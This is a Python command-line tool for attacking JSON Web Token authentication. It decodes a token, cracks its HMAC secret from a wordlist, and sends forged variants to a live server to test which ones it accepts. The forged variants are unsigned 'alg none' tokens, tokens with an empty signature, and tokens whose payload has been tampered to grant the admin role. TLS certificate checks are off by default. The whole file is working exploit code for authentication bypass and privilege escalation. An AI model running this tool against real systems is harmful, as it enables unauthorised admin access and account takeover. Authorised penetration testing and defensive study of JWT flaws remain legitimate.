#!/usr/bin/env python3
import argparse
import base64
import hashlib
import hmac
import json
import re
import ssl
import sys
import time
import urllib.error
import urllib.request

DIGESTS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
ROLE_KEYS = ("role", "roles", "admin", "is_admin", "isadmin", "scope", "scopes", "groups", "permissions", "privileges")
IDENTITY_KEYS = ("sub", "username", "user", "name", "email", "uid", "id", "user_id")
HEADER_KEYS = ("jku", "x5u", "x5c", "kid", "jwk")
VARIANT_DETAIL = {
    "alg-none": "carries alg none and no signature",
    "alg-none-kept-signature": "carries alg none with the original signature left in place",
    "alg-None": "carries alg None with no signature",
    "empty-signature": "has an empty HS256 signature",
    "tampered-payload": "keeps the original signature over a payload with elevated roles",
}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def context(verify):
    ctx = ssl.create_default_context()
    if not verify:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    return ctx


def b64dec(part):
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))


def b64enc(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def encode(header, payload, signature):
    return "%s.%s.%s" % (b64enc(json.dumps(header, separators=(",", ":")).encode()),
                         b64enc(json.dumps(payload, separators=(",", ":")).encode()), signature)


def split(token):
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise ValueError("a JWS has three dot-separated parts, this one has %d" % len(parts))
    return parts


def sign(message, secret, alg):
    return b64enc(hmac.new(secret, message.encode(), DIGESTS[alg]).digest())


def read_request(path):
    with open(path, encoding="utf-8", errors="replace", newline="") as handle:
        raw = handle.read().replace("\r\n", "\n")
    head, _, body = raw.partition("\n\n")
    lines = head.split("\n")
    method, target = lines[0].split(" ")[:2]
    headers = []
    for line in lines[1:]:
        if ":" in line:
            name, value = line.split(":", 1)
            headers.append((name.strip(), value.strip()))
    host = next((value for name, value in headers if name.lower() == "host"), "")
    scheme = "https" if target.startswith("https://") or host.endswith(":443") else "http"
    url = target if target.startswith("http") else "%s://%s%s" % (scheme, host, target)
    return method.upper(), url, headers, body.rstrip("\n").encode()


def send(method, url, headers, body, timeout, verify):
    opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=context(verify)))
    request = urllib.request.Request(url, data=body if method != "GET" else None, headers=dict(headers), method=method)
    started = time.time()
    try:
        with opener.open(request, timeout=timeout) as response:
            return response.status, response.read(), time.time() - started
    except urllib.error.HTTPError as error:
        return error.code, error.read(), time.time() - started


def escalate(payload):
    changed = dict(payload)
    touched = False
    for key in ROLE_KEYS:
        if key in changed:
            value = changed[key]
            changed[key] = sorted(set(value + ["admin"])) if isinstance(value, list) else "admin"
            touched = True
    if not touched:
        changed["role"] = "admin"
    return changed


def analyse(header, parts, payload):
    alg = str(header.get("alg", ""))
    notes = []
    if not alg:
        notes.append("header has no alg: non-standard token, test how the server verifies it")
    elif alg.lower() == "none":
        notes.append("token is unsigned (alg none): whoever issues it controls the claims")
    elif alg in DIGESTS:
        notes.append("alg %s is symmetric: the token is only as strong as the secret; run --wordlist" % alg)
    elif alg[:2] in ("RS", "ES", "PS"):
        notes.append("alg %s is asymmetric: look for algorithm confusion (alg=HS256 signed with the public key) and jku/x5u key injection" % alg)
    else:
        notes.append("alg %s is not a standard JWS algorithm; test how the server parses it" % alg)
    for key in HEADER_KEYS:
        if key in header:
            notes.append("header carries %s: try pointing it at a key you control" % key)
    if not parts[2]:
        notes.append("signature is empty")
    now = int(time.time())
    exp = payload.get("exp")
    if exp is None:
        notes.append("no exp claim: the token never expires on its own")
    elif isinstance(exp, (int, float)):
        if exp < now:
            notes.append("token expired %d seconds ago" % (now - exp))
        elif exp - now > 365 * 86400:
            notes.append("token lifetime over a year (%d days left)" % ((exp - now) // 86400))
    identities = {key: payload[key] for key in IDENTITY_KEYS if key in payload}
    roles = {key: payload[key] for key in ROLE_KEYS if key in payload}
    return {"alg": alg, "identity": identities, "roles": roles, "exp": exp, "notes": notes}


def crack(parts, alg, wordlist):
    message = parts[0] + "." + parts[1]
    with open(wordlist, encoding="utf-8", errors="replace") as handle:
        for line in handle:
            secret = line.rstrip("\r\n")
            if secret and hmac.compare_digest(sign(message, secret.encode(), alg), parts[2]):
                return secret
    return None


def build_request(method, url, headers, body, token):
    raw_body = body.decode("utf-8", errors="replace")
    if "{token}" in raw_body or "{token}" in url or any("{token}" in value for _, value in headers):
        filled = [(name, value.replace("{token}", token)) for name, value in headers]
        if token == "":
            filled = [(name, value) for name, value in filled if not (name.lower() == "authorization" and value.strip().lower() in ("", "bearer"))]
        return method, url.replace("{token}", token), filled, raw_body.replace("{token}", token).encode()
    if token == "":
        return method, url, [(n, v) for n, v in headers if n.lower() != "authorization"], body
    for name, value in headers:
        if name.lower() == "authorization":
            return method, url, [(n, re.sub(r"(?i)^(bearer\s+).*$", lambda m: m.group(1) + token, v) if n.lower() == "authorization" else v)
                                 for n, v in headers], body
    return method, url, headers + [("Authorization", "Bearer " + token)], body


parser = argparse.ArgumentParser(description="Decode a JWT, flag weak header and claim combinations, check the secret against a wordlist and "
                                             "test online whether the server accepts unsigned, empty-signature or tampered tokens.")
source = parser.add_mutually_exclusive_group(required=True)
source.add_argument("--token", help="the JWT")
source.add_argument("--token-file", help="file holding the JWT on its first line")
source.add_argument("--header", help='an Authorization header value such as "Bearer eyJ..."')
parser.add_argument("--secret", help="single secret to test offline")
parser.add_argument("--wordlist", help="file with candidate secrets, one per line (offline HMAC check)")
parser.add_argument("--request-file", help="raw request that uses the token: a {token} placeholder or an Authorization header")
parser.add_argument("--url", help="URL of an authenticated GET endpoint that reads the token from an Authorization: Bearer header")
parser.add_argument("--verify", action="store_true", help="enforce TLS certificate checks")
parser.add_argument("--timeout", type=float, default=10)
parser.add_argument("--json", action="store_true", help="print the report as JSON")
args = parser.parse_args()

if args.token is not None:
    token = args.token
elif args.header is not None:
    token = args.header.split(" ", 1)[1] if " " in args.header else args.header
else:
    with open(args.token_file, encoding="utf-8") as handle:
        token = handle.readline().strip()
try:
    parts = split(token)
    header = json.loads(b64dec(parts[0]) or b"{}")
    payload = json.loads(b64dec(parts[1]) or b"{}")
except (ValueError, json.JSONDecodeError) as error:
    print("jwt_inspect: cannot parse the token: %s" % error)
    sys.exit(2)

analysis = analyse(header, parts, payload)
report = {"header": header, "payload": payload, "analysis": analysis, "findings": [], "online": None}
if analysis["alg"] in DIGESTS and (args.secret is not None or args.wordlist):
    message = parts[0] + "." + parts[1]
    if args.secret is not None:
        matched = hmac.compare_digest(sign(message, args.secret.encode(), analysis["alg"]), parts[2])
        report["secret"] = "match" if matched else "no match"
        if matched:
            report["findings"].append("secret confirmed: %s" % args.secret)
    if args.wordlist:
        found = crack(parts, analysis["alg"], args.wordlist)
        if found:
            report["findings"].append("secret cracked with the wordlist: %s" % found)
        report["wordlist"] = found or "no candidate matched"

if args.url or args.request_file:
    if args.request_file:
        method, url, headers, body = read_request(args.request_file)
    else:
        method, url, headers, body = "GET", args.url, [], b""
    typ = header.get("typ", "JWT")
    variants = [("alg-none", encode({"alg": "none", "typ": typ}, payload, "")),
                ("alg-none-kept-signature", encode({"alg": "none", "typ": typ}, payload, parts[2])),
                ("alg-None", encode({"alg": "None", "typ": typ}, payload, "")),
                ("empty-signature", encode({"alg": "HS256", "typ": typ}, payload, "")),
                ("tampered-payload", encode(header, escalate(payload), parts[2]))]

    def probe(candidate):
        return send(*build_request(method, url, headers, body, candidate), args.timeout, args.verify)

    anonymous_status, anonymous_body, _ = probe("")
    original_status, original_body, _ = probe(token)
    original_lower = original_body.lower()
    results = [{"variant": "anonymous", "status": anonymous_status, "length": len(anonymous_body), "accepted": anonymous_status < 300},
               {"variant": "original", "status": original_status, "length": len(original_body), "accepted": original_status < 300}]
    for name, candidate in variants:
        status, text, _ = probe(candidate)
        accepted = status < 300 and (anonymous_status >= 300 or text != anonymous_body)
        results.append({"variant": name, "status": status, "length": len(text), "accepted": accepted,
                        "reflects_admin": b"admin" in text.lower() and b"admin" not in original_lower})
        if accepted:
            report["findings"].append("%s accepted: the server answers %d to a token that %s (original %d, anonymous %d)" % (
                name, status, VARIANT_DETAIL[name], original_status, anonymous_status))
    if original_status >= 300:
        report["findings"].append("the original token is not accepted (%d): the online checks compare against this status" % original_status)
    report["online"] = results

if args.json:
    print(json.dumps(report, indent=2, default=str))
else:
    print("header: %s" % json.dumps(header, default=str))
    print("payload: %s" % json.dumps(payload, default=str))
    for note in analysis["notes"]:
        print("  note: %s" % note)
    if "secret" in report:
        print("secret: %s" % report["secret"])
    if "wordlist" in report:
        print("wordlist: %s" % report["wordlist"])
    if report["online"]:
        print("online checks:")
        for item in report["online"]:
            print("  %-24s status %s %s" % (item["variant"], item["status"], "ACCEPTED" if item["accepted"] else "rejected"))
    print("findings:")
    for finding in report["findings"] or ["none"]:
        print("  - %s" % finding)
